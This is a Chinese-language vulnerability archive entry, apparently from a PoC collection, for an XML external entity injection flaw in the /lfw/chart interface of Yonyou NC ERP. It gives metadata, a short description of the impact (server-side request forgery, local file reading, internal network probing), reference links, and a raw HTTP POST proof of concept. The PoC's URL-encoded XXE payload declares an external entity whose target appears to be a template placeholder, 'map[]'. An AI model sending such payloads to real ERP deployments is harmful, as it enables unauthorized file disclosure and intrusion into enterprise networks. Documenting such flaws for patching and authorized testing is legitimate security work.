---
title: 用友NC /lfw/chart XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: 用友
product: 用友NC
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/cKjCmXwqHZxStzgmZ7NA-GdDv9-jxq_egDIcpXEE_RE6VEy92aRGHPawZH8BEYSalrIwq006_ilCLCaa8mHCB9HZ2hfl6ppQctLS
references:
- https://cn-sec.com/archives/tag/lfw
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-23770
- https://cn-sec.com/archives/2416894.html
- https://www.scribd.com/document/870380103/2025-Attack-Defense-Vulnerability-List
- https://cn-sec.com/archives/2517579.html
- https://mrxn.net/jswz/yonyou-nc-portaltemplate-importTemplate-xxe.html
---

# 用友NC /lfw/chart XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cKjCmXwqHZxStzgmZ7NA-GdDv9-jxq_egDIcpXEE_RE6VEy92aRGHPawZH8BEYSalrIwq006_ilCLCaa8mHCB9HZ2hfl6ppQctLS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：用友NC
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

用友NC（Yonyou NC）是用友网络科技股份有限公司面向大型企业集团推出的企业级ERP管理平台，是大型企业数字化转型的首选平台。该产品采用多层架构设计，涵盖财务管理、供应链管理、人力资源管理、资产管理等核心业务模块，支持多组织、多账簿、多币种的复杂业务场景，广泛应用于制造、能源、交通、金融等国民经济重点行业。用友NC /lfw/chart 接口存在XML外部实体注入漏洞，攻击者可利用该漏洞发起服务器端请求伪造攻击，读取本地文件或探测内网服务。

## PoC

```http
POST /lfw/chart HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 298
Content-Type: application/x-www-form-urlencoded
Accept-Encoding: gzip

type=pie&xmlstr=%3C?xml%20version=%271.0%27%20encoding=%27UTF-8%27?%3E%3C!DOCTYPE%20ANY%20[%3C!ENTITY%20pqn%20SYSTEM%20%22map[]%22%3E]%3E%3Cchartdataset%3E%3Cparam%3E%3Ctitle%3E%26pqn;%3C/title%3E%3C/param%3E%3Cchart%3E%3Cname%3EUAP%3C/name%3E%3Ccount%3E1%3C/count%3E%3C/chart%3E%3C/chartdataset%3E
```

独立文件：[`pocs/2026/2026_用友nc-lfw-chart-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_用友nc-lfw-chart-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/tag/lfw
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-23770
- https://cn-sec.com/archives/2416894.html
- https://www.scribd.com/document/870380103/2025-Attack-Defense-Vulnerability-List
- https://cn-sec.com/archives/2517579.html
- https://mrxn.net/jswz/yonyou-nc-portaltemplate-importTemplate-xxe.html
